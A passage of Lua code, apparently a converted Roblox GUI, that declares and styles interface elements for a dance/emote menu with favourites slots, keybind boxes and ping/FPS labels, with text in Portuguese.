	["_Atalho20"] = Instance.new("TextBox");
	["_UICorner78"] = Instance.new("UICorner");
	["_UITextSizeConstraint87"] = Instance.new("UITextSizeConstraint");
	["_UIStroke35"] = Instance.new("UIStroke");
	["_Favoritar20"] = Instance.new("TextButton");
	["_Limite35"] = Instance.new("UITextSizeConstraint");
	["_Executar20"] = Instance.new("BindableEvent");
	["_Joryde"] = Instance.new("TextButton");
	["_UITextSizeConstraint88"] = Instance.new("UITextSizeConstraint");
	["_UICorner79"] = Instance.new("UICorner");
	["_Titulo27"] = Instance.new("TextLabel");
	["_UITextSizeConstraint89"] = Instance.new("UITextSizeConstraint");
	["_Atalho21"] = Instance.new("TextBox");
	["_UICorner80"] = Instance.new("UICorner");
	["_UITextSizeConstraint90"] = Instance.new("UITextSizeConstraint");
	["_UIStroke36"] = Instance.new("UIStroke");
	["_Favoritar21"] = Instance.new("TextButton");
	["_Limite36"] = Instance.new("UITextSizeConstraint");
	["_Executar21"] = Instance.new("BindableEvent");
	["_Disco Dance"] = Instance.new("TextButton");
	["_UITextSizeConstraint91"] = Instance.new("UITextSizeConstraint");
	["_UICorner81"] = Instance.new("UICorner");
	["_Titulo28"] = Instance.new("TextLabel");
	["_UITextSizeConstraint92"] = Instance.new("UITextSizeConstraint");
	["_Atalho22"] = Instance.new("TextBox");
	["_UICorner82"] = Instance.new("UICorner");
	["_UITextSizeConstraint93"] = Instance.new("UITextSizeConstraint");
	["_UIStroke37"] = Instance.new("UIStroke");
	["_Favoritar22"] = Instance.new("TextButton");
	["_Limite37"] = Instance.new("UITextSizeConstraint");
	["_Executar22"] = Instance.new("BindableEvent");
	["_Some Dance"] = Instance.new("TextButton");
	["_UITextSizeConstraint94"] = Instance.new("UITextSizeConstraint");
	["_UICorner83"] = Instance.new("UICorner");
	["_Titulo29"] = Instance.new("TextLabel");
	["_UITextSizeConstraint95"] = Instance.new("UITextSizeConstraint");
	["_Atalho23"] = Instance.new("TextBox");
	["_UICorner84"] = Instance.new("UICorner");
	["_UITextSizeConstraint96"] = Instance.new("UITextSizeConstraint");
	["_UIStroke38"] = Instance.new("UIStroke");
	["_Favoritar23"] = Instance.new("TextButton");
	["_Limite38"] = Instance.new("UITextSizeConstraint");
	["_Executar23"] = Instance.new("BindableEvent");
	["_Titulo30"] = Instance.new("TextLabel");
	["_UITextSizeConstraint97"] = Instance.new("UITextSizeConstraint");
	["_UIPadding16"] = Instance.new("UIPadding");
	["_UIListLayout5"] = Instance.new("UIListLayout");
}

-- Properties:

Converted["_HPX"].ResetOnSpawn = false
Converted["_HPX"].ZIndexBehavior = Enum.ZIndexBehavior.Sibling
Converted["_HPX"]:SetAttribute("HPXRuntime", true)
HPX_RUNTIME.gui = Converted["_HPX"]
Converted["_HPX"].Name = "HPX"
Converted["_HPX"].Parent = game:GetService("CoreGui")

Converted["_mainFrame"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_mainFrame"].BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Converted["_mainFrame"].BorderColor3 = Color3.fromRGB(255, 255, 255)
Converted["_mainFrame"].BorderSizePixel = 0
Converted["_mainFrame"].Position = UDim2.new(0.5, 0, 0.5, 0)
Converted["_mainFrame"].Size = UDim2.new(0.59353739, 0, 0.64943254, 0)
Converted["_mainFrame"].Name = "mainFrame"
Converted["_mainFrame"].Parent = Converted["_HPX"]

Converted["_configUS"].BackgroundColor3 = Color3.fromRGB(170.0000050663948, 170.0000050663948, 170.0000050663948)
Converted["_configUS"].BackgroundTransparency = 0.800000011920929
Converted["_configUS"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_configUS"].BorderSizePixel = 0
Converted["_configUS"].Position = UDim2.new(0.31099999, 0, 0.167999998, 0)
Converted["_configUS"].Size = UDim2.new(0.675999999, 0, 0.809000015, 0)
Converted["_configUS"].Visible = false
Converted["_configUS"].ZIndex = 10
Converted["_configUS"].Name = "configUS"
Converted["_configUS"].Parent = Converted["_mainFrame"]

Converted["_ImageLabel"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_ImageLabel"].BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Converted["_ImageLabel"].BorderColor3 = Color3.fromRGB(140.00000685453415, 140.00000685453415, 160.00000566244125)
Converted["_ImageLabel"].BorderSizePixel = 4
Converted["_ImageLabel"].Position = UDim2.new(0.217463896, 0, 0.238652825, 0)
Converted["_ImageLabel"].Size = UDim2.new(0.366675138, 0, 0.397426426, 0)
Converted["_ImageLabel"].Parent = Converted["_configUS"]

Converted["_UICorner"].Parent = Converted["_ImageLabel"]

Converted["_UIStroke"].Color = Color3.fromRGB(255, 255, 255)
Converted["_UIStroke"].Parent = Converted["_ImageLabel"]

Converted["_username"].Font = Enum.Font.FredokaOne
Converted["_username"].Text = "player name"
Converted["_username"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_username"].TextScaled = true
Converted["_username"].TextSize = 16
Converted["_username"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_username"].TextWrapped = true
Converted["_username"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_username"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_username"].BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Converted["_username"].BackgroundTransparency = 1
Converted["_username"].BorderColor3 = Color3.fromRGB(255, 0, 0)
Converted["_username"].BorderSizePixel = 0
Converted["_username"].Position = UDim2.new(0.600850463, 0, 0.0838860869, 0)
Converted["_username"].Size = UDim2.new(0.36814189, 0, 0.0669598281, 0)
Converted["_username"].Name = "username"
Converted["_username"].Parent = Converted["_configUS"]

Converted["_UITextSizeConstraint"].MaxTextSize = 16
Converted["_UITextSizeConstraint"].Parent = Converted["_username"]

Converted["_pingLabel"].Font = Enum.Font.FredokaOne
Converted["_pingLabel"].Text = "ping"
Converted["_pingLabel"].TextColor3 = Color3.fromRGB(0, 255, 0)
Converted["_pingLabel"].TextScaled = true
Converted["_pingLabel"].TextSize = 16
Converted["_pingLabel"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_pingLabel"].TextWrapped = true
Converted["_pingLabel"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_pingLabel"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_pingLabel"].BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Converted["_pingLabel"].BackgroundTransparency = 1
Converted["_pingLabel"].BorderColor3 = Color3.fromRGB(255, 255, 255)
Converted["_pingLabel"].BorderSizePixel = 0
Converted["_pingLabel"].Position = UDim2.new(0.575257063, 0, 0.163886085, 0)
Converted["_pingLabel"].Size = UDim2.new(0.317712843, 0, 0.0669598356, 0)
Converted["_pingLabel"].Name = "pingLabel"
Converted["_pingLabel"].Parent = Converted["_configUS"]

Converted["_UITextSizeConstraint1"].MaxTextSize = 16
Converted["_UITextSizeConstraint1"].Parent = Converted["_pingLabel"]

Converted["_fpsLabel"].Font = Enum.Font.LuckiestGuy
Converted["_fpsLabel"].Text = "fps"
Converted["_fpsLabel"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_fpsLabel"].TextScaled = true
Converted["_fpsLabel"].TextSize = 16
Converted["_fpsLabel"].TextWrapped = true
Converted["_fpsLabel"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_fpsLabel"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_fpsLabel"].BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Converted["_fpsLabel"].BackgroundTransparency = 1
Converted["_fpsLabel"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_fpsLabel"].BorderSizePixel = 0
Converted["_fpsLabel"].Position = UDim2.new(0.575446486, 0, 0.243886128, 0)
Converted["_fpsLabel"].Size = UDim2.new(0.317334026, 0, 0.0670000091, 0)
Converted["_fpsLabel"].Name = "fpsLabel"
Converted["_fpsLabel"].Parent = Converted["_configUS"]

Converted["_UITextSizeConstraint2"].MaxTextSize = 16
Converted["_UITextSizeConstraint2"].Parent = Converted["_fpsLabel"]

Converted["_platformLabel"].Font = Enum.Font.FredokaOne
Converted["_platformLabel"].Text = "PLATAFORMA"
Converted["_platformLabel"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_platformLabel"].TextScaled = true
Converted["_platformLabel"].TextSize = 16
Converted["_platformLabel"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_platformLabel"].TextWrapped = true
Converted["_platformLabel"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_platformLabel"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_platformLabel"].BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Converted["_platformLabel"].BackgroundTransparency = 1
Converted["_platformLabel"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_platformLabel"].BorderSizePixel = 0
Converted["_platformLabel"].Position = UDim2.new(0.575257063, 0, 0.323886067, 0)
Converted["_platformLabel"].Size = UDim2.new(0.316955268, 0, 0.0669598356, 0)
Converted["_platformLabel"].Name = "platformLabel"
Converted["_platformLabel"].Parent = Converted["_configUS"]

Converted["_UITextSizeConstraint3"].MaxTextSize = 16
Converted["_UITextSizeConstraint3"].Parent = Converted["_platformLabel"]

Converted["_tecla H"].Font = Enum.Font.FredokaOne
Converted["_tecla H"].Text = "Atalho :   H"
Converted["_tecla H"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_tecla H"].TextScaled = true
Converted["_tecla H"].TextSize = 16
Converted["_tecla H"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_tecla H"].TextWrapped = true
Converted["_tecla H"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_tecla H"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_tecla H"].BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Converted["_tecla H"].BackgroundTransparency = 1
Converted["_tecla H"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_tecla H"].BorderSizePixel = 0
Converted["_tecla H"].Position = UDim2.new(0.575067699, 0, 0.40388611, 0)
Converted["_tecla H"].Size = UDim2.new(0.317334086, 0, 0.0669598356, 0)
Converted["_tecla H"].Name = "tecla H"
Converted["_tecla H"].Parent = Converted["_configUS"]

Converted["_UITextSizeConstraint4"].MaxTextSize = 16
Converted["_UITextSizeConstraint4"].Parent = Converted["_tecla H"]

Converted["_UICorner1"].BottomLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner1"].BottomRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner1"].CornerRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner1"].TopLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner1"].TopRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner1"].Parent = Converted["_configUS"]

Converted["_Favoritos"].BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Favoritos"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Favoritos"].BorderSizePixel = 0
Converted["_Favoritos"].ClipsDescendants = true
Converted["_Favoritos"].Position = UDim2.new(0.0341243856, 0, 0.46859014, 0)
Converted["_Favoritos"].Size = UDim2.new(0.946951687, 0, 0.504821122, 0)
Converted["_Favoritos"].Name = "Favoritos"
Converted["_Favoritos"].Parent = Converted["_configUS"]

Converted["_UIStroke1"].Parent = Converted["_Favoritos"]

Converted["_UICorner2"].Parent = Converted["_Favoritos"]

Converted["_UIStroke2"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke2"].Color = Color3.fromRGB(255, 255, 255)
Converted["_UIStroke2"].Thickness = 1.2000000476837158
Converted["_UIStroke2"].Parent = Converted["_Favoritos"]

Converted["_Titulo"].Font = Enum.Font.GothamBold
Converted["_Titulo"].Text = "Favoritos"
Converted["_Titulo"].TextColor3 = Color3.fromRGB(250.00000029802322, 250.00000029802322, 252.00000017881393)
Converted["_Titulo"].TextScaled = true
Converted["_Titulo"].TextWrapped = true
Converted["_Titulo"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo"].BackgroundTransparency = 1
Converted["_Titulo"].BorderSizePixel = 0
Converted["_Titulo"].Position = UDim2.new(0.0399999991, 0, 0.0450000018, 0)
Converted["_Titulo"].Size = UDim2.new(0.629999995, 0, 0.159999996, 0)
Converted["_Titulo"].ZIndex = 2
Converted["_Titulo"].AutoLocalize = false
Converted["_Titulo"].Name = "Titulo"
Converted["_Titulo"].Parent = Converted["_Favoritos"]

Converted["_Limite"].MaxTextSize = 22
Converted["_Limite"].Name = "Limite"
Converted["_Limite"].Parent = Converted["_Titulo"]

Converted["_Contagem"].Font = Enum.Font.GothamBold
Converted["_Contagem"].Text = "0 / 4"
Converted["_Contagem"].TextColor3 = Color3.fromRGB(255, 205.00000298023224, 80.00000283122063)
Converted["_Contagem"].TextScaled = true
Converted["_Contagem"].TextWrapped = true
Converted["_Contagem"].TextXAlignment = Enum.TextXAlignment.Right
Converted["_Contagem"].BackgroundTransparency = 1
Converted["_Contagem"].BorderSizePixel = 0
Converted["_Contagem"].Position = UDim2.new(0.76700002, 0, 0.0549999997, 0)
Converted["_Contagem"].Size = UDim2.new(0.189999998, 0, 0.140000001, 0)
Converted["_Contagem"].ZIndex = 2
Converted["_Contagem"].AutoLocalize = false
Converted["_Contagem"].Name = "Contagem"
Converted["_Contagem"].Parent = Converted["_Favoritos"]

Converted["_Limite1"].MaxTextSize = 16
Converted["_Limite1"].Name = "Limite"
Converted["_Limite1"].Parent = Converted["_Contagem"]

Converted["_Dica"].Font = Enum.Font.GothamMedium
Converted["_Dica"].Text = "Marque a estrela ao lado de um comando."
Converted["_Dica"].TextColor3 = Color3.fromRGB(183.00000429153442, 184.00000423192978, 195.0000035762787)
Converted["_Dica"].TextScaled = true
Converted["_Dica"].TextWrapped = true
Converted["_Dica"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Dica"].BackgroundTransparency = 1
Converted["_Dica"].BorderSizePixel = 0
Converted["_Dica"].Position = UDim2.new(0.0399999991, 0, 0.217999995, 0)
Converted["_Dica"].Size = UDim2.new(0.920000017, 0, 0.104999997, 0)
Converted["_Dica"].ZIndex = 2
Converted["_Dica"].AutoLocalize = false
Converted["_Dica"].Name = "Dica"
Converted["_Dica"].Parent = Converted["_Favoritos"]

Converted["_Limite2"].MaxTextSize = 14
Converted["_Limite2"].Name = "Limite"
Converted["_Limite2"].Parent = Converted["_Dica"]

Converted["_Lista"].BackgroundTransparency = 1
Converted["_Lista"].Position = UDim2.new(0.0379999988, 0, 0.370000005, 0)
Converted["_Lista"].Size = UDim2.new(0.924000025, 0, 0.569999993, 0)
Converted["_Lista"].Name = "Lista"
Converted["_Lista"].Parent = Converted["_Favoritos"]

Converted["_Grade"].CellPadding = UDim2.new(0.0320000015, 0, 0.0960000008, 0)
Converted["_Grade"].CellSize = UDim2.new(0.483999997, 0, 0.451999992, 0)
Converted["_Grade"].FillDirectionMaxCells = 2
Converted["_Grade"].SortOrder = Enum.SortOrder.LayoutOrder
Converted["_Grade"].Name = "Grade"
Converted["_Grade"].Parent = Converted["_Lista"]

Converted["_Favorito1"].Font = Enum.Font.GothamBold
Converted["_Favorito1"].Text = ""
Converted["_Favorito1"].TextColor3 = Color3.fromRGB(250.00000029802322, 250.00000029802322, 252.00000017881393)
Converted["_Favorito1"].TextScaled = true
Converted["_Favorito1"].TextWrapped = true
Converted["_Favorito1"].BackgroundColor3 = Color3.fromRGB(23.000000528991222, 23.000000528991222, 27.000000290572643)
Converted["_Favorito1"].BorderSizePixel = 0
Converted["_Favorito1"].LayoutOrder = 1
Converted["_Favorito1"].Size = UDim2.new(1, 0, 1, 0)
Converted["_Favorito1"].ZIndex = 2
Converted["_Favorito1"].AutoLocalize = false
Converted["_Favorito1"].Name = "Favorito1"
Converted["_Favorito1"].Parent = Converted["_Lista"]

Converted["_Limite3"].MaxTextSize = 16
Converted["_Limite3"].Name = "Limite"
Converted["_Limite3"].Parent = Converted["_Favorito1"]

Converted["_Cantos"].BottomLeftRadius = UDim.new(0.189999998, 0)
Converted["_Cantos"].BottomRightRadius = UDim.new(0.189999998, 0)
Converted["_Cantos"].CornerRadius = UDim.new(0.189999998, 0)
Converted["_Cantos"].TopLeftRadius = UDim.new(0.189999998, 0)
Converted["_Cantos"].TopRightRadius = UDim.new(0.189999998, 0)
Converted["_Cantos"].Name = "Cantos"
Converted["_Cantos"].Parent = Converted["_Favorito1"]

Converted["_Estrela"].Font = Enum.Font.SourceSansBold
Converted["_Estrela"].Text = "?"
Converted["_Estrela"].TextColor3 = Color3.fromRGB(127.00000002980232, 128.0000075697899, 137.00000703334808)
Converted["_Estrela"].TextScaled = true
Converted["_Estrela"].TextWrapped = true
Converted["_Estrela"].BackgroundTransparency = 1
Converted["_Estrela"].BorderSizePixel = 0
Converted["_Estrela"].Position = UDim2.new(0.0199999996, 0, 0.0799999982, 0)
Converted["_Estrela"].Size = UDim2.new(0.180000007, 0, 0.839999974, 0)
Converted["_Estrela"].ZIndex = 3
Converted["_Estrela"].AutoLocalize = false
Converted["_Estrela"].Name = "Estrela"
Converted["_Estrela"].Parent = Converted["_Favorito1"]

Converted["_Limite4"].MaxTextSize = 22
Converted["_Limite4"].Name = "Limite"
Converted["_Limite4"].Parent = Converted["_Estrela"]

Converted["_Titulo1"].Font = Enum.Font.GothamBold
Converted["_Titulo1"].Text = "Livre"
Converted["_Titulo1"].TextColor3 = Color3.fromRGB(150.0000062584877, 150.0000062584877, 160.00000566244125)
Converted["_Titulo1"].TextScaled = true
Converted["_Titulo1"].TextWrapped = true
Converted["_Titulo1"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo1"].BackgroundTransparency = 1
Converted["_Titulo1"].BorderSizePixel = 0
Converted["_Titulo1"].Position = UDim2.new(0.215000004, 0, 0.140000001, 0)
Converted["_Titulo1"].Size = UDim2.new(0.535000026, 0, 0.720000029, 0)
Converted["_Titulo1"].ZIndex = 3
Converted["_Titulo1"].AutoLocalize = false
Converted["_Titulo1"].Name = "Titulo"
Converted["_Titulo1"].Parent = Converted["_Favorito1"]

Converted["_Limite5"].MaxTextSize = 16
Converted["_Limite5"].Name = "Limite"
Converted["_Limite5"].Parent = Converted["_Titulo1"]

Converted["_Tecla"].Font = Enum.Font.FredokaOne
Converted["_Tecla"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Tecla"].PlaceholderText = "—"
Converted["_Tecla"].Text = ""
Converted["_Tecla"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Tecla"].TextScaled = true
Converted["_Tecla"].TextSize = 15
Converted["_Tecla"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Tecla"].TextWrapped = true
Converted["_Tecla"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Tecla"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Tecla"].BorderSizePixel = 0
Converted["_Tecla"].Position = UDim2.new(0.763999999, 0, 0.170000002, 0)
Converted["_Tecla"].Size = UDim2.new(0.209999993, 0, 0.660000026, 0)
Converted["_Tecla"].Visible = false
Converted["_Tecla"].ZIndex = 4
Converted["_Tecla"].AutoLocalize = false
Converted["_Tecla"].Name = "Tecla"
Converted["_Tecla"].Parent = Converted["_Favorito1"]

Converted["_UICorner3"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner3"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner3"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner3"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner3"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner3"].Parent = Converted["_Tecla"]

Converted["_UITextSizeConstraint5"].MaxTextSize = 16
Converted["_UITextSizeConstraint5"].Parent = Converted["_Tecla"]

Converted["_Favorito2"].Font = Enum.Font.GothamBold
Converted["_Favorito2"].Text = ""
Converted["_Favorito2"].TextColor3 = Color3.fromRGB(250.00000029802322, 250.00000029802322, 252.00000017881393)
Converted["_Favorito2"].TextScaled = true
Converted["_Favorito2"].TextWrapped = true
Converted["_Favorito2"].BackgroundColor3 = Color3.fromRGB(23.000000528991222, 23.000000528991222, 27.000000290572643)
Converted["_Favorito2"].BorderSizePixel = 0
Converted["_Favorito2"].LayoutOrder = 2
Converted["_Favorito2"].Size = UDim2.new(1, 0, 1, 0)
Converted["_Favorito2"].ZIndex = 2
Converted["_Favorito2"].AutoLocalize = false
Converted["_Favorito2"].Name = "Favorito2"
Converted["_Favorito2"].Parent = Converted["_Lista"]

Converted["_Limite6"].MaxTextSize = 16
Converted["_Limite6"].Name = "Limite"
Converted["_Limite6"].Parent = Converted["_Favorito2"]

Converted["_Cantos1"].BottomLeftRadius = UDim.new(0.189999998, 0)
Converted["_Cantos1"].BottomRightRadius = UDim.new(0.189999998, 0)
Converted["_Cantos1"].CornerRadius = UDim.new(0.189999998, 0)
Converted["_Cantos1"].TopLeftRadius = UDim.new(0.189999998, 0)
Converted["_Cantos1"].TopRightRadius = UDim.new(0.189999998, 0)
Converted["_Cantos1"].Name = "Cantos"
Converted["_Cantos1"].Parent = Converted["_Favorito2"]

Converted["_Estrela1"].Font = Enum.Font.SourceSansBold
Converted["_Estrela1"].Text = "?"
Converted["_Estrela1"].TextColor3 = Color3.fromRGB(127.00000002980232, 128.0000075697899, 137.00000703334808)
Converted["_Estrela1"].TextScaled = true
Converted["_Estrela1"].TextWrapped = true
Converted["_Estrela1"].BackgroundTransparency = 1
Converted["_Estrela1"].BorderSizePixel = 0
Converted["_Estrela1"].Position = UDim2.new(0.0199999996, 0, 0.0799999982, 0)
Converted["_Estrela1"].Size = UDim2.new(0.180000007, 0, 0.839999974, 0)
Converted["_Estrela1"].ZIndex = 3
Converted["_Estrela1"].AutoLocalize = false
Converted["_Estrela1"].Name = "Estrela"
Converted["_Estrela1"].Parent = Converted["_Favorito2"]

Converted["_Limite7"].MaxTextSize = 22
Converted["_Limite7"].Name = "Limite"
Converted["_Limite7"].Parent = Converted["_Estrela1"]

Converted["_Titulo2"].Font = Enum.Font.GothamBold
Converted["_Titulo2"].Text = "Livre"
Converted["_Titulo2"].TextColor3 = Color3.fromRGB(150.0000062584877, 150.0000062584877, 160.00000566244125)
Converted["_Titulo2"].TextScaled = true
Converted["_Titulo2"].TextWrapped = true
Converted["_Titulo2"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo2"].BackgroundTransparency = 1
Converted["_Titulo2"].BorderSizePixel = 0
Converted["_Titulo2"].Position = UDim2.new(0.215000004, 0, 0.140000001, 0)
Converted["_Titulo2"].Size = UDim2.new(0.535000026, 0, 0.720000029, 0)
Converted["_Titulo2"].ZIndex = 3
Converted["_Titulo2"].AutoLocalize = false
Converted["_Titulo2"].Name = "Titulo"
Converted["_Titulo2"].Parent = Converted["_Favorito2"]

Converted["_Limite8"].MaxTextSize = 16
Converted["_Limite8"].Name = "Limite"
Converted["_Limite8"].Parent = Converted["_Titulo2"]

Converted["_Tecla1"].Font = Enum.Font.FredokaOne
Converted["_Tecla1"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Tecla1"].PlaceholderText = "—"
Converted["_Tecla1"].Text = ""
Converted["_Tecla1"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Tecla1"].TextScaled = true
Converted["_Tecla1"].TextSize = 15
Converted["_Tecla1"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Tecla1"].TextWrapped = true
Converted["_Tecla1"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Tecla1"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Tecla1"].BorderSizePixel = 0
Converted["_Tecla1"].Position = UDim2.new(0.763999999, 0, 0.170000002, 0)
Converted["_Tecla1"].Size = UDim2.new(0.209999993, 0, 0.660000026, 0)
Converted["_Tecla1"].Visible = false
Converted["_Tecla1"].ZIndex = 4
Converted["_Tecla1"].AutoLocalize = false
Converted["_Tecla1"].Name = "Tecla"
Converted["_Tecla1"].Parent = Converted["_Favorito2"]

Converted["_UICorner4"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner4"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner4"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner4"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner4"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner4"].Parent = Converted["_Tecla1"]

Converted["_UITextSizeConstraint6"].MaxTextSize = 16
Converted["_UITextSizeConstraint6"].Parent = Converted["_Tecla1"]

Converted["_Favorito3"].Font = Enum.Font.GothamBold
Converted["_Favorito3"].Text = ""
Converted["_Favorito3"].TextColor3 = Color3.fromRGB(250.00000029802322, 250.00000029802322, 252.00000017881393)
Converted["_Favorito3"].TextScaled = true
Converted["_Favorito3"].TextWrapped = true
Converted["_Favorito3"].BackgroundColor3 = Color3.fromRGB(23.000000528991222, 23.000000528991222, 27.000000290572643)
Converted["_Favorito3"].BorderSizePixel = 0
Converted["_Favorito3"].LayoutOrder = 3
Converted["_Favorito3"].Size = UDim2.new(1, 0, 1, 0)
Converted["_Favorito3"].ZIndex = 2
Converted["_Favorito3"].AutoLocalize = false
Converted["_Favorito3"].Name = "Favorito3"
Converted["_Favorito3"].Parent = Converted["_Lista"]

Converted["_Limite9"].MaxTextSize = 16
Converted["_Limite9"].Name = "Limite"
Converted["_Limite9"].Parent = Converted["_Favorito3"]

Converted["_Cantos2"].BottomLeftRadius = UDim.new(0.189999998, 0)
Converted["_Cantos2"].BottomRightRadius = UDim.new(0.189999998, 0)
Converted["_Cantos2"].CornerRadius = UDim.new(0.189999998, 0)
Converted["_Cantos2"].TopLeftRadius = UDim.new(0.189999998, 0)
Converted["_Cantos2"].TopRightRadius = UDim.new(0.189999998, 0)
Converted["_Cantos2"].Name = "Cantos"
Converted["_Cantos2"].Parent = Converted["_Favorito3"]

Converted["_Estrela2"].Font = Enum.Font.SourceSansBold
Converted["_Estrela2"].Text = "?"
Converted["_Estrela2"].TextColor3 = Color3.fromRGB(127.00000002980232, 128.0000075697899, 137.00000703334808)
Converted["_Estrela2"].TextScaled = true
Converted["_Estrela2"].TextWrapped = true
Converted["_Estrela2"].BackgroundTransparency = 1
Converted["_Estrela2"].BorderSizePixel = 0
Converted["_Estrela2"].Position = UDim2.new(0.0199999996, 0, 0.0799999982, 0)
Converted["_Estrela2"].Size = UDim2.new(0.180000007, 0, 0.839999974, 0)
Converted["_Estrela2"].ZIndex = 3
Converted["_Estrela2"].AutoLocalize = false
Converted["_Estrela2"].Name = "Estrela"
Converted["_Estrela2"].Parent = Converted["_Favorito3"]

Converted["_Limite10"].MaxTextSize = 22
Converted["_Limite10"].Name = "Limite"
Converted["_Limite10"].Parent = Converted["_Estrela2"]

Converted["_Titulo3"].Font = Enum.Font.GothamBold
Converted["_Titulo3"].Text = "Livre"
Converted["_Titulo3"].TextColor3 = Color3.fromRGB(150.0000062584877, 150.0000062584877, 160.00000566244125)
Converted["_Titulo3"].TextScaled = true
Converted["_Titulo3"].TextWrapped = true
Converted["_Titulo3"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo3"].BackgroundTransparency = 1
Converted["_Titulo3"].BorderSizePixel = 0
Converted["_Titulo3"].Position = UDim2.new(0.215000004, 0, 0.140000001, 0)
Converted["_Titulo3"].Size = UDim2.new(0.535000026, 0, 0.720000029, 0)
Converted["_Titulo3"].ZIndex = 3
Converted["_Titulo3"].AutoLocalize = false
Converted["_Titulo3"].Name = "Titulo"
Converted["_Titulo3"].Parent = Converted["_Favorito3"]

Converted["_Limite11"].MaxTextSize = 16
Converted["_Limite11"].Name = "Limite"
Converted["_Limite11"].Parent = Converted["_Titulo3"]

Converted["_Tecla2"].Font = Enum.Font.FredokaOne
Converted["_Tecla2"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Tecla2"].PlaceholderText = "—"
Converted["_Tecla2"].Text = ""
Converted["_Tecla2"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Tecla2"].TextScaled = true
Converted["_Tecla2"].TextSize = 15
Converted["_Tecla2"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Tecla2"].TextWrapped = true
Converted["_Tecla2"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Tecla2"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Tecla2"].BorderSizePixel = 0
Converted["_Tecla2"].Position = UDim2.new(0.763999999, 0, 0.170000002, 0)
Converted["_Tecla2"].Size = UDim2.new(0.209999993, 0, 0.660000026, 0)
Converted["_Tecla2"].Visible = false
Converted["_Tecla2"].ZIndex = 4
Converted["_Tecla2"].AutoLocalize = false
Converted["_Tecla2"].Name = "Tecla"
Converted["_Tecla2"].Parent = Converted["_Favorito3"]

Converted["_UICorner5"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner5"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner5"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner5"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner5"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner5"].Parent = Converted["_Tecla2"]

Converted["_UITextSizeConstraint7"].MaxTextSize = 16
